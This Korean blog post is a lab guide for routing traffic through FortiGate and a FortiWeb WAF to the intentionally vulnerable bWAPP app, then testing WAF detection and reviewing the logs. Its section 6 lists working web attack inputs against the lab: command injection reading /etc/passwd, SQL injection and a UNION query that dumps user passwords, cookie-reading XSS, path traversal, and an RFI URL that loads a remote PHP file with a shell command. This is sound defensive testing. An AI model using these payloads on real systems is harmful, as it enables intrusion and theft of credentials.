---
layout: post
title: "FortiGate·FortiWeb·Snort 웹 보안 실습: 전체 구성과 검증 가이드"
date: 2026-11-11 10:52:30 +0900
permalink: /posts/fortigate-fortiweb-waf/
categories: [cyber-security, Network, NGFW]
tags: [FortiGate, FortiWeb, Snort, WAF, bWAPP, VMware, SQL Injection, XSS]
---
## 1. 실습 목표와 전체 구성

VMware Workstation에 외부 테스트망과 내부 서버망을 나누고, 두 망 사이에 FortiGate를 배치했다. 보호 대상은 bee-box의 bWAPP이다. Kali에서 보낸 웹 요청은 FortiGate의 접근 정책을 통과한 뒤 FortiWeb으로 들어간다. FortiWeb은 요청의 URL, 파라미터, 본문을 검사하고 허용한 요청을 bWAPP으로 전달한다.

이 글은 네트워크 연결, 방화벽 정책, Reverse Proxy 설정, 웹 공격 테스트 순서로 구성했다. Snort는 내부망의 패킷 분석용 머신으로 배치했다. 실시간 IDS 연동은 패킷 수집 경로를 준비한 뒤 진행할 후속 항목이다.

핵심 목표는 <b>bWAPP의 웹 서비스에 접근하려면 FortiWeb을 반드시 경유하도록 만드는 것</b>이다. 

### 전체 인프라 구성도

![FortiGate·FortiWeb WAF 실습 화면 01](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-01.png)

### 장비별 역할과 주소

| 구성 요소 | 인터페이스 / IP | 연결망 | 역할 |
| --- | --- | --- | --- |
| Kali Linux | eth0 / 192.168.2.50/24 | VMnet8 | 외부 테스트 클라이언트. eth1은 사용하지 않음 |
| FortiGate | port1 / 192.168.2.100/24 | VMnet8 | 외부 측 인터페이스 |
| FortiGate | port2 / 192.168.20.100/24 | VMnet1 | 내부 측 게이트웨이 |
| Windows 7 | vNIC / 192.168.20.202/24 | VMnet1 | 내부 클라이언트, WAF 우회 차단 검증 |
| Snort | eth0 / 192.168.20.101/24 | VMnet1 | IDS 실습 머신 |
| FortiWeb | port1 / 192.168.20.105/24 | VMnet1 | WAF 인터페이스 및 관리 접근 |
| bWAPP / bee-box | eth0 / 192.168.20.205/24 | VMnet1 | 보호 대상 웹 애플리케이션 |
| VMware NAT Gateway | 192.168.2.254 | VMnet8 | 호스트를 통한 외부 네트워크 연결 |

VMnet8은 192.168.2.0/24를 사용하는 VMware NAT 네트워크다. Kali와 FortiGate port1을 이 망에 연결한다. 이 글의 ‘외부’는 FortiGate 바깥쪽 실습망을 뜻한다. Kali 자체는 사설 IP를 사용한다.

VMnet1은 192.168.20.0/24를 사용하는 Host-only 네트워크다. FortiGate port2, FortiWeb, bWAPP, Windows 7, Snort가 여기에 연결된다. Host-only 네트워크에는 VMware NAT 서비스가 붙지 않으므로 외부 통신이 필요한 VM은 FortiGate를 게이트웨이로 사용한다. Kali의 eth1은 연결하지 않아 내부망으로 바로 들어가는 경로를 없앴다.

가상 자원은 아래 VMware 설정 화면에 기록했다. Snort 머신의 OS는 Kali GNU/Linux 2018.1이다. 엔진 버전은 <code>snort -V</code>, FortiOS 버전과 라이선스 상태는 <code>get system status</code>로 확인한다.

FortiGate-VM 평가 라이선스는 버전과 발급 방식에 따라 달라진다. FortiOS 7.2.1부터는 FortiCare 계정으로 활성화하는 영구 평가 라이선스가 도입됐으며, 이전 평가 방식에는 15일 제한이 있다. 장비별 라이선스 화면에서 만료일, 허용 vCPU, 보안 서비스 상태를 기록한다. FortiWeb의 평가 조건은 FortiGate와 별도로 확인한다. [Fortinet 라이선스 문서](https://docs.fortinet.com/document/fortigate/7.2.5/administration-guide/441460/permanent-trial-mode-for-fortigate-vm)

![FortiGate·FortiWeb WAF 실습 화면 02](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-02.png)

<i>그림 1. FortiGate VM의 가상 자원 </i>

![FortiGate·FortiWeb WAF 실습 화면 03](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-03.png)

<i>그림 2. FortiWeb VM의 가상 자원</i>

### NGFW, WAF, IDS의 역할 구분

<table header-row="true">
<tr>
<td>
장비
</td>
<td>
핵심 기능
</td>
</tr>
<tr>
<td>
FortiGate NGFW
</td>
<td>
라우팅과 방화벽 정책
</td>
</tr>
<tr>
<td>
FortiWeb WAF
</td>
<td>
Reverse Proxy와 웹 보안 정책
</td>
</tr>
<tr>
<td>
Snort IDS
</td>
<td>
패킷 관찰과 규칙 기반 경고
</td>
</tr>
<tr>
<td>
bWAPP
</td>
<td>
백엔드 애플리케이션과 데이터베이스 
</td>
</tr>
</table>

FortiGate에서는 출발지·목적지·포트를 기준으로 통신을 허용한다. HTTP가 허용된 뒤 요청 안에 들어 있는 SQL 구문이나 스크립트는 FortiWeb의 웹 보호 정책으로 검사한다. Snort는 수집한 패킷을 룰과 비교해 경고를 남긴다. IDS로 실행한 Snort의 경고와 FortiWeb의 차단 동작은 각각의 로그에서 확인한다.

## 2. 네트워크 경로부터 확인하기

외부 웹 요청의 목표 경로는 다음과 같다.

<b>Kali eth0 → VMnet8 → FortiGate port1 → FortiGate port2 → FortiWeb 192.168.20.105:80 → bWAPP</b>

내부 Windows 7은 FortiWeb과 같은 서브넷이므로 다음 경로를 사용한다.

<b>Windows 7 → VMnet1 → FortiWeb 웹 서비스 VIP → bWAPP</b>

같은 VMnet1의 Windows 7과 bWAPP 사이 통신은 일반적으로 FortiGate를 경유하지 않는다. 따라서 FortiGate의 외부 접근 정책만으로 내부 클라이언트의 bWAPP 직접 접근까지 막을 수는 없다.

### Kali의 내부망 경로

Kali가 VMnet8에만 연결되어 있다면 192.168.20.0/24로 가는 패킷을 FortiGate에 전달할 경로가 필요하다. 먼저 현재 설정을 확인한다.

```bash
ip -br addr
ip route
ip route get 192.168.20.105

traceroute 192.168.20.105
```

![FortiGate·FortiWeb WAF 실습 화면 04](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-04.png)

그림 3. Kali에서 FortiWeb까지의 경로 확인. Kali에 설정할 다음 홉은 같은 VMnet8에 있는 FortiGate port1의 192.168.2.100이다. 192.168.20.100은 FortiGate의 내부 인터페이스 주소다.

내부망 경로가 없다면 다음과 같이 추가한다. 이 명령은 현재 실행 중인 네트워크 설정에 적용된다.

```bash
sudo ip route replace 192.168.20.0/24 via 192.168.2.100 dev eth0
ip route get 192.168.20.105
```

조회 결과에서 <code>via 192.168.2.100 dev eth0</code>를 확인한다. 인터넷 기본 경로가 192.168.2.254여도 내부망 목적지는 더 구체적인 /24 경로를 따른다. 재부팅 후에도 유지하려면 사용 중인 NetworkManager 연결 프로파일에 같은 경로를 저장한다.

FortiWeb에는 외부 클라이언트 192.168.2.50으로 돌아갈 라우팅 경로가 필요하다. FortiGate에서 Source NAT를 끈 구성에서는 FortiWeb이 Kali의 원래 IP를 보게 된다. FortiWeb의 기본 게이트웨이를 192.168.20.100으로 지정하거나, 192.168.2.0/24에 대한 정적 경로를 해당 게이트웨이로 추가한다.

세션 추적은 연결 상태를 관리하고, 라우팅 테이블은 패킷을 보낼 다음 홉을 결정한다. FortiGate가 기존 세션의 응답을 허용할 때도 패킷을 전달할 경로는 필요하다. FortiWeb과 bWAPP은 같은 /24 서브넷이므로 ARP로 상대 MAC 주소를 얻어 직접 통신한다.

### FortiGate 라우팅 테이블

FortiGate에서 다음 명령으로 확인한다.

```txt
get router info routing-table all
```

![FortiGate·FortiWeb WAF 실습 화면 05](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-05.png)

그림 4. fortigate의 라우팅 테이블

| 항목 | 의미 |
| --- | --- |
| S\* 기본 경로 | 더 구체적인 경로가 없는 목적지는 vmware nat인 192.168.2.254로 전달 |
| C 192.168.2.0/24 | 외부 실습망은 port1에 직접 연결 |
| C 192.168.20.0/24 | 내부 실습망은 port2에 직접 연결 |

## 3. FortiGate 방화벽 정책

Kali가 FortiWeb으로 시작하는 연결은 port1에서 들어와 port2로 나간다. 정책의 목적지 주소는 192.168.20.105/32, 서비스는 HTTP(TCP 80)로 지정한다. HTTPS를 실제로 서비스할 때 TCP 443을 추가한다. 주소 객체와 서비스 객체를 구분해 설정한다.

| 정책 항목 | 설계 |
| --- | --- |
| Incoming Interface | port1 |
| Outgoing Interface | port2 |
| Source | Kali 192.168.2.50/32 |
| Destination | FortiWeb 서비스 주소 192.168.20.105/32 |
| Service | 실제 공개한 HTTP 또는 HTTPS 포트 |
| Action | ACCEPT |
| Source NAT | 반환 경로가 준비된 라우팅 구성에서는 비활성화 |
| Logging | 허용 트래픽 기록 활성화 |

![FortiGate·FortiWeb WAF 실습 화면 06](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-06.png)

![FortiGate·FortiWeb WAF 실습 화면 07](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-07.png)

<i>그림5. fortigate 방화벽 정책(port 1 → port2)구성 후 attach</i>

외부에서 bWAPP 192.168.20.205의 웹 포트로 직접 들어가는 연결은 차단한다. 일반 IPv4 전달 정책은 위에서 아래로 검사해 처음 일치한 정책을 적용한다. 기존에 내부망 전체를 허용하는 정책이 있다면 허용 대상을 WAF 주소로 줄이거나, bWAPP 직접 접근 차단 정책을 그 위에 배치한다.

허용 정책의 로그를 켜고 Kali에서 정상 HTTP 요청을 보낸다. Forward Traffic 로그에서 출발지 192.168.2.50, 목적지 192.168.20.105, 목적지 포트 80, 적용된 정책 ID를 확인한다. 동일 세션의 응답은 상태 추적에 따라 처리된다. 내부 장비가 외부로 새 연결을 시작하는 경우에는 별도의 port2 → port1 정책이 필요하다.

![FortiGate·FortiWeb WAF 실습 화면 08](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-08.png)

그림 6. 칼리에서 nmap으로 bWAPP의 포트를 스캐닝한 결과 

![FortiGate·FortiWeb WAF 실습 화면 09](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-09.png)

그림 6.5 kali에서 bwapp 페이지에 접근

아래는 정책의 Action을 DENY로 변경해 접속 변화를 비교하는 단계다. 테스트 후에는 WAF 목적지의 허용 정책을 복구한다. bWAPP 직접 접근 차단 정책과 WAF 접근 허용 정책을 분리하면 두 경로를 각각 검증하기 쉽다.

![FortiGate·FortiWeb WAF 실습 화면 10](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-10.png)

![FortiGate·FortiWeb WAF 실습 화면 11](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-11.png)

### HTTP 연결 확인

```bash
curl --noproxy '*' -v --connect-timeout 5 http://192.168.20.105/bWAPP/login.php
```

<code>--noproxy '*'</code>는 환경변수에 등록된 프록시를 사용하지 않고 요청을 보낸다. 브라우저에서만 실패하면 Firefox 프록시와 Burp 리스너를 확인한다. TCP 연결 자체가 실패하면 라우팅·FortiGate 정책·FortiWeb 리스너 순서로 점검한다.

FortiGate에서 패킷이 들어오고 나가는 위치를 볼 때는 다음 명령을 사용한다. 종료는 Ctrl+C다.

```txt
diagnose sniffer packet any 'host 192.168.20.105 and tcp port 80' 4 20 l
```

port1에 SYN이 들어오고 port2로 나가는지, 반대 방향으로 SYN/ACK가 돌아오는지 확인한다.

## 4. FortiWeb Reverse Proxy 구성

FortiWeb의 인터페이스 설정은 <b>port1 = 192.168.20.105/24, IPv4 Manual</b>이다. HTTPS·SSH·PING 등의 IPv4 Access Options는 장비 관리 접근에 관한 설정이다. 

본문의 접속 예제는 <code>http://192.168.20.105/bWAPP/</code>를 사용한다. 이 주소로 서비스를 제공하려면 192.168.20.105를 수신 주소로 사용하는 Virtual Server와 HTTP Server Policy를 연결해야 한다. 인터페이스의 HTTP·HTTPS 관리 허용 옵션은 관리자 페이지 접근 설정이다. 관리 서비스와 애플리케이션 서비스가 같은 IP·포트를 점유하면 관리 포트를 바꾸거나 서비스 VIP를 분리한다.

Reverse Proxy에서는 TCP 연결이 두 구간으로 나뉜다. Kali는 FortiWeb과 연결하고, FortiWeb은 bWAPP과 새 연결을 만든다. 요청을 검사한 후 백엔드로 전달하며 응답도 FortiWeb을 통해 클라이언트로 돌려준다.

| 설정 객체 | 이 실습에서 맡는 역할 |
| --- | --- |
| Virtual Server | 클라이언트 요청을 받을 서비스 IP |
| Server Pool | 요청을 전달할 bWAPP 주소와 포트 |
| Health Check | 백엔드가 연결과 응답을 처리하는지 확인 |
| Web Protection Profile | SQLi·XSS 등 검사 규칙과 처리 동작 |
| Server Policy | 수신 주소·서비스·백엔드·보호 프로파일 연결 |

[Fortinet Reverse Proxy 트래픽 흐름](https://docs.fortinet.com/document/fortiweb/7.6.6/administration-guide/958682/traffic-flow-of-reverse-proxy-mode)

### 실습에서 먼저 확정할 값

<table header-row="true">
<tr>
<td>
항목
</td>
<td>
값 / 상태
</td>
</tr>
<tr>
<td>
FortiWeb port1
</td>
<td>
192.168.20.105/24 확인
</td>
</tr>
<tr>
<td>
운영 모드
</td>
<td>
Reverse Proxy 
</td>
</tr>
<tr>
<td>
백엔드
</td>
<td>
192.168.20.205
</td>
</tr>
<tr>
<td>
백엔드 HTTP 포트
</td>
<td>
80 사용. 443은 Apache TLS 리스너 설정 후 추가
</td>
</tr>
<tr>
<td>
웹 서비스 수신 주소
</td>
<td>
본문 테스트 URL은 192.168.20.105:80 사용. Virtual Server와 Server Policy에서 수신 설정 확인
</td>
</tr>
</table>

![FortiGate·FortiWeb WAF 실습 화면 12](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-12.png)

### 설정 순서

1. <b>운영 모드 확인:</b> Reverse Proxy 모드인지 확인한다. 모드 변경이 필요하면 현재 설정을 백업하고 영향 범위를 확인한다.
2. <b>백엔드 확인:</b> bee-box의 Apache가 192.168.20.205:80에서 응답하는지 점검한다.
3. <b>Server Pool 생성:</b> 이름 예시 <code>pool-bwapp</code>, 멤버 192.168.20.205:80. Health Check는 실제 정상 응답을 주는 경로와 상태 코드를 기준으로 한다. 로그인 리다이렉트를 실패로 오인하지 않도록 설정한다.
4. <b>Virtual Server 생성:</b> 이름 예시 <code>vs-bwapp</code>. 실제 선택한 웹 서비스 VIP와 port1을 연결한다.
5. <b>보호 프로파일 준비:</b> SQL Injection·XSS 등 필요한 검사와 로깅을 설정한다. 정상 요청을 먼저 확인한 뒤 탐지 모드와 차단 모드의 차이를 비교한다.
6. <b>Server Policy 생성:</b> 이름 예시 <code>policy-bwapp</code>. Virtual Server, HTTP/HTTPS 서비스, Server Pool, 보호 프로파일을 연결한다.
7. <b>정상 요청 확인:</b> 클라이언트에서 웹 VIP 또는 도메인으로 접속하여 bWAPP 로그인 화면이 반환되는지 확인한다.

FortiWeb 버전에 따라 메뉴명이 달라질 수 있으므로 위 객체 간 연결 관계를 기준으로 설정 화면을 찾는다. HTTPS를 사용하면 클라이언트–WAF와 WAF–백엔드 구간의 TLS 설정을 각각 기록한다.

bee-box에서 서비스와 백엔드 연결을 확인하는 예시다.

```bash
sudo netstat -lntp | grep ':80'
curl -I http://127.0.0.1/bWAPP/login.php
sudo tcpdump -ni eth0 'tcp dst port 80'
```

이 상태에서 클라이언트가 WAF VIP로 접속한다. tcpdump에 나타나는 백엔드 연결의 출발 IP를 기록한다. 기본 Reverse Proxy 동작에서는 FortiWeb의 인터페이스 IP가 백엔드 연결의 출발지가 된다. Client Real IP를 켜면 클라이언트 IP를 출발지로 사용하는 구성이 가능하다. 이 실습의 호스트 방화벽 규칙은 출발지가 192.168.20.105인 프록시 연결을 기준으로 작성했다.

X-Forwarded-For는 HTTP 헤더에 클라이언트 주소를 전달하는 방식이다. 패킷의 출발지 IP를 바꾸는 Client Real IP와 구분한다. Apache가 원래 클라이언트 주소를 기록하도록 설정할 때는 신뢰할 프록시 주소도 함께 제한한다. [Fortinet HTTP Server Policy 문서](https://docs.fortinet.com/document/fortiweb/7.4.11/administration-guide/201872/configuring-an-http-server-policy)

## 5. bWAPP이 FortiWeb을 반드시 경유하도록 만들기

FortiWeb과 bWAPP은 같은 VMnet1에 연결되어 있다. 따라서 내부 Windows 7에서 192.168.20.205로 직접 접속하면 WAF를 거치지 않는 경로가 존재한다. 이 실습에서는 <b>bWAPP 호스트에서 웹 포트의 출발 IP를 제한</b>하여 경유를 강제한다.

FortiGate에서는 외부의 bWAPP 직접 접근을 차단하고, bWAPP 호스트에서는 내부 클라이언트까지 포함해 WAF가 아닌 출발지의 웹 접근을 차단한다. 두 제어를 함께 검증한다.

### HTTP 80만 제한하는 실습 예시

다음 예시는 tcpdump로 <b>FortiWeb의 실제 백엔드 출발 IP가 192.168.20.105인 것을 확인한 경우에만</b> 사용한다. 출발 IP 보존 기능이 활성화되어 있다면 이 규칙을 그대로 적용하지 말고 프록시 설정과 분리망 설계를 먼저 검토한다.

먼저 현재 규칙을 확인·백업한다. 별도 실습 체인이 이미 존재하면 중복 생성하지 말고 기존 구성을 확인한다.

```bash
sudo sh -c 'iptables-save > /root/iptables-before-bwapp.rules'
sudo iptables -L INPUT -n -v --line-numbers
```

실습용 체인을 준비한 뒤 웹 트래픽만 해당 체인으로 보낸다.

```bash
sudo iptables -N BWAPP_WEB_ONLY
sudo iptables -A BWAPP_WEB_ONLY -s 192.168.20.105/32 -j ACCEPT
sudo iptables -A BWAPP_WEB_ONLY -j REJECT --reject-with tcp-reset
sudo iptables -I INPUT 1 -i eth0 -p tcp --dport 80 -j BWAPP_WEB_ONLY
```

이 예시는 eth0로 들어오는 TCP 80에만 적용된다. HTTPS 443이나 추가 웹 포트를 실제 서비스한다면 해당 포트에도 동일한 접근 제한이 필요하다. SSH 등 관리 포트는 별도 정책으로 관리한다.

```bash
sudo iptables -L BWAPP_WEB_ONLY -n -v --line-numbers
```

Windows 7에서 bWAPP으로 직접 접속하면 REJECT 카운터가, WAF를 통해 접근하면 허용 카운터가 증가하는지 확인한다. 정상 WAF 요청이 거부되면 백엔드 출발 IP와 인터페이스부터 다시 확인한다.

해당 실습 규칙만 제거하는 원복 절차는 다음과 같다.

```bash
sudo iptables -D INPUT -i eth0 -p tcp --dport 80 -j BWAPP_WEB_ONLY
sudo iptables -F BWAPP_WEB_ONLY
sudo iptables -X BWAPP_WEB_ONLY
```

규칙을 적용한 뒤 WAF 경유 요청과 bWAPP 직접 요청을 번갈아 보내 ACCEPT·REJECT 카운터를 확인한다. 재부팅 후에는 규칙 유지 여부도 점검한다.

다음 구성에서는 bWAPP 전용 VMnet 또는 VLAN을 만들고 FortiWeb의 백엔드 인터페이스와 bWAPP을 연결할 수 있다. 클라이언트 VM이 백엔드와 같은 L2 네트워크에 붙지 않도록 배치하면 직접 접근 경로를 줄일 수 있다.

## 6. 웹 공격 요청과 FortiWeb 차단 로그

테스트 주소는 WAF의 192.168.20.105를 사용한다. bWAPP에 로그인한 뒤 보안 레벨, 요청 방식(GET/POST), 입력값, 테스트 시각을 기록한다. 먼저 일반 검색어나 정상 경로로 요청해 페이지가 동작하는지 확인하고 공격 문자열을 입력한다.

탐지 모드와 차단 모드를 비교할 때는 같은 요청과 같은 bWAPP 보안 레벨을 사용한다. 탐지 모드에서는 이벤트와 백엔드 처리 결과를, 차단 모드에서는 이벤트의 Action과 차단 응답을 기록한다.

### 6.1 iFrame Injection

bWAPP의 iFrame Injection은 입력값이 iframe의 속성에 삽입되는 과정을 확인하는 항목이다. 아래 문자열은 기존 속성의 따옴표와 태그를 닫고 새 iframe을 추가하는 형태다. <code>ParamUrl</code> 파라미터 값으로 입력한다.

\<iframe src="javascript:alert('XSS')">\</iframe>

```html
robots.txt" height="250" width="250"></iframe><iframe frameborder="0" src="htmli_get.php" height="500" width="700">
```

원래 요청 경로는 <code>/bWAPP/iframei.php</code>이며 <code>ParamWidth=250</code>, <code>ParamHeight=250</code>을 함께 사용한다. Burp Repeater에서 파라미터를 편집한다면 전송 전에 URL 인코딩을 적용한다. 서버에 전달된 값과 응답 HTML에서 생성된 iframe을 비교한다.

FortiWeb 로그에서는 탐지한 파라미터 이름, 매칭 문자열, 공격 유형, Action을 확인한다. 브라우저에서 추가 프레임이 표시되는지도 함께 기록한다.

![FortiGate·FortiWeb WAF 실습 화면 13](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-13.png)

### 6.2 OS Command Injection

OS Command Injection 페이지에서 호스트 입력값 뒤에 셸 구분자를 붙인다. 애플리케이션이 입력값을 셸 명령으로 조합하면 뒤에 붙인 명령도 실행될 수 있다. 아래는 기존 실습에 사용한 두 입력이다.

```bash
www.google.com ; cat /etc/passwd | head -3
```

<code>;</code>는 앞 명령의 성공 여부와 관계없이 다음 명령을 실행한다. <code>cat /etc/passwd</code>의 출력 중 앞 세 줄을 <code>head -3</code>으로 표시한다.

![FortiGate·FortiWeb WAF 실습 화면 14](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-14.png)

```bash
www.google.com && cat /etc/passwd | head -3
```

<code>&&</code> 뒤의 명령은 앞 명령이 성공했을 때 실행된다. DNS 조회나 외부 연결이 실패하면 두 입력의 결과가 달라질 수 있다. 응답 본문에서 계정 파일의 출력 여부를 확인하고 WAF 이벤트에서 명령 실행 관련 탐지 내역을 대조한다.

![FortiGate·FortiWeb WAF 실습 화면 15](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-15.png)

### 6.3 SQL Injection — GET/Search와 POST/Search

GET/Search에서는 검색값이 URL 쿼리 문자열에, POST/Search에서는 요청 본문에 들어간다. 두 항목에 같은 입력을 넣고 WAF가 어느 위치에서 값을 탐지하는지 비교한다. 정상 검색어의 결과 건수와 아래 입력의 결과 건수도 함께 기록한다.

```sql
1' or 1=1 #
```

작은따옴표로 기존 문자열을 닫고 <code>OR 1=1</code>로 참인 조건을 추가한다. MySQL의 <code>#</code>는 뒤쪽 쿼리를 주석으로 처리한다. URL에 직접 입력할 때 <code>#</code>는 브라우저의 fragment 구분자이므로 <code>%23</code>으로 인코딩해 전송한다.

![FortiGate·FortiWeb WAF 실습 화면 16](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-16.png)

```sql
0' union select all 1,concat(id,login),password,email,secret,6,7 from users #
```

위 입력은 bWAPP 실습 DB의 <code>users</code> 데이터를 원래 조회 결과에 결합한다. SELECT 항목은 일곱 개이며 원래 쿼리의 컬럼 수와 맞아야 한다. <code>concat(id,login)</code>은 두 값을 한 출력 컬럼으로 합치고 <code>UNION ALL</code>은 중복 제거 없이 결과를 결합한다. 컬럼 수나 타입이 맞지 않으면 SQL 오류가 발생한다.

WAF 로그에서는 <code>UNION</code>, 조건식, 주석 문자 중 어떤 구문이 규칙에 매칭됐는지 확인한다. SQL 오류가 나온 요청도 입력값과 WAF Action을 함께 남긴다.

![FortiGate·FortiWeb WAF 실습 화면 17](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-17.png)

### 6.4 Reflected XSS — GET과 POST

First name과 Last name에 아래 값을 각각 입력한다. 입력한 스크립트가 응답 HTML에 반영되고 브라우저에서 실행되는지 확인한다.

```html
<script>alert("test1")</script>
<script>alert(document.cookie)</script>
```

첫 번째 입력은 스크립트 실행 여부를 팝업으로 보여준다. 두 번째 입력은 현재 문서에서 JavaScript로 읽을 수 있는 쿠키를 표시한다. HttpOnly 속성이 있는 쿠키는 <code>document.cookie</code>에 표시되지 않는다. 팝업 화면과 응답 HTML, FortiWeb의 XSS 이벤트를 함께 확인한다.

![FortiGate·FortiWeb WAF 실습 화면 18](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-18.png)

### 6.5 Directory Traversal과 파일 포함

Directory Traversal은 경로 입력을 조작해 지정된 디렉터리 밖의 파일이나 디렉터리에 접근하는 기법이다. <code>../</code>는 상위 디렉터리 이동, <code>/etc</code>는 루트부터 시작하는 절대 경로다. 파일 목록 조회와 파일 내용 출력은 각각의 실습 페이지에서 비교한다.

```txt
http://192.168.20.105/bWAPP/directory_traversal_2.php?directory=../../../../etc
http://192.168.20.105/bWAPP/directory_traversal_2.php?directory=/etc
```

요청 파라미터와 응답의 파일 목록·파일 내용을 확인하고, WAF 로그에서 경로 순회 탐지와 처리 결과를 기록한다.

![FortiGate·FortiWeb WAF 실습 화면 19](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-19.png)

```txt
http://192.168.20.105/bWAPP/directory_traversal_1.php?page=../../../../etc/passwd
http://192.168.20.105/bWAPP/directory_traversal_1.php?page=/etc/passwd
```

요청 파라미터와 응답의 파일 목록·파일 내용을 확인하고, WAF 로그에서 경로 순회 탐지와 처리 결과를 기록한다.

![FortiGate·FortiWeb WAF 실습 화면 20](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-20.png)

### 6.6 Local File Inclusion / Remote File Inclusion

파일 포함 기능은 전달받은 경로를 서버 코드의 include 계열 처리에 사용하는 경우에 발생한다. LFI는 서버 내부 파일, RFI는 외부 URL을 대상으로 한다. RFI 동작에는 PHP의 URL 파일 포함 관련 설정도 영향을 준다.

```txt
http://192.168.20.105/bWAPP/rlfi.php?language=../../../../etc/passwd&action=go
```

위 요청은 <code>language</code>에 로컬 파일 경로를 지정한다. 응답에서 파일 내용이 노출되는지 확인한다.

![FortiGate·FortiWeb WAF 실습 화면 21](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-21.png)

기존 RFI 캡처에 사용한 요청은 다음과 같다. 외부 PHP 파일의 현재 내용은 확인하지 않았으며, 아래 주소는 당시 입력 기록으로 남긴다. 재현할 때는 실습망에서 직접 관리하는 서버의 고정된 테스트 파일을 사용한다.

```txt
http://192.168.20.105/bWAPP/rlfi.php?language=http://blog.kakaocdn.net/dn/q8s5y/btrGg1EzbAG/bDcfKh3MCkvzz8L1Q7XnkK/tfile.php&action=go&cmd=cat /etc/passwd
```

기록 끝의 공백은 전송할 때 <code>%20</code>으로 인코딩한다. WAF 이벤트에서는 외부 URL을 포함한 파라미터와 RFI 탐지 내역을 확인한다.

![FortiGate·FortiWeb WAF 실습 화면 22](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-22.png)

### 대시보드 확인

Status 대시보드의 Attack Log Widget에서 테스트 시각의 이벤트를 찾고 상세 로그를 연다. 공격 유형별 건수는 전체 발생 추이를 볼 때 사용하고, 개별 요청은 아래 항목으로 대조한다.

| 로그 항목 | 확인 내용 |
| --- | --- |
| 시간 | 브라우저 요청 및 Apache 로그와 같은 테스트인지 확인 |
| Source IP | Kali 주소 또는 앞단 NAT 주소 |
| Host·URL·파라미터 | 요청한 실습 페이지와 입력 위치 |
| Server Policy | 요청에 적용된 서비스 정책 |
| Attack Type·Signature | 탐지 유형과 매칭 규칙 |
| Action | 경고 기록, 차단 등 실제 처리 동작 |
| 응답 | 브라우저의 차단 화면·상태 코드·응답 본문 |

아래 캡처는 공격 테스트와 이벤트 확인 기록이다. 상세 필드값은 각 로그 화면에서 확인한다.

![FortiGate·FortiWeb WAF 실습 화면 23](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-23.png)

![FortiGate·FortiWeb WAF 실습 화면 24](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-24.png)

![FortiGate·FortiWeb WAF 실습 화면 25](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-25.png)

![FortiGate·FortiWeb WAF 실습 화면 26](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-26.png)

![FortiGate·FortiWeb WAF 실습 화면 27](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-27.png)

![FortiGate·FortiWeb WAF 실습 화면 28](/assets/images/posts/fortigate-fortiweb-waf/fortigate-fortiweb-waf-28.png)

### 테스트 순서

1. WAF 주소에서 bWAPP에 로그인하고 정상 요청을 보낸다.
2. 보안 레벨과 FortiWeb 정책 모드를 기록한다.
3. 공격 입력을 한 번 전송하고 시각·URL·파라미터를 남긴다.
4. Attack Log에서 같은 요청의 정책명·탐지 유형·Action을 확인한다.
5. Apache 접근 로그에서 백엔드 전달 여부를 확인한다.
6. 응답 본문과 브라우저 동작을 캡처한다.

```bash
sudo tail -f /var/log/apache2/access.log /var/log/apache2/error.log
```

차단 페이지는 WAF Action과 연결해 기록한다. HTTP 200 응답에서는 검색 결과, 파일 내용, 스크립트 실행 등 해당 시나리오의 동작을 기록한다. 요청에 고유한 테스트 값을 넣거나 초 단위 시각을 맞추면 여러 로그에서 같은 요청을 찾기 쉽다.

### Snort에서 패킷을 확인하는 방법

Snort VM을 VMnet1에 연결해도 다른 두 VM 사이의 유니캐스트 패킷이 자동으로 복제되지는 않는다. 실시간 분석에는 미러링 또는 인라인 수집 구성이 필요하다. 현재 구성에서는 bee-box에서 수집한 PCAP을 Snort 머신으로 복사해 오프라인 분석할 수 있다.

```bash
# bee-box에서 실행: WAF와 백엔드 사이 HTTP 패킷 수집
sudo tcpdump -ni eth0 -s 0 -w /tmp/bwapp-http.pcap 'tcp port 80 and host 192.168.20.105'
```

정상 요청과 공격 요청을 전송한 뒤 Ctrl+C로 수집을 종료한다. PCAP을 Snort 머신으로 복사한 다음 설치된 엔진 버전을 확인한다. 아래 명령은 Snort 2 기준이다.

```bash
snort -V
sudo snort -T -c /etc/snort/snort.conf
sudo snort -q -A console -c /etc/snort/snort.conf -r /tmp/bwapp-http.pcap
```

경고는 로딩된 룰의 매칭 결과다. 이 PCAP의 수집 위치는 WAF 뒤쪽이므로 FortiWeb이 전달한 요청이 포함된다. WAF가 앞에서 차단한 공격은 Kali 쪽 패킷과 FortiWeb 로그로 확인한다. HTTPS로 암호화된 구간을 수집하면 HTTP 본문 분석에는 복호화된 트래픽이 필요하다.

### 실습 결과 기록표

| ID | 출발지 / 목적지 | 기대 결과 | 실제 결과 | 증빙 |
| --- | --- | --- | --- | --- |
| T01 | Kali → WAF VIP → bWAPP | 정상 페이지 반환 | 미측정 | 화면·WAF/백엔드 로그 |
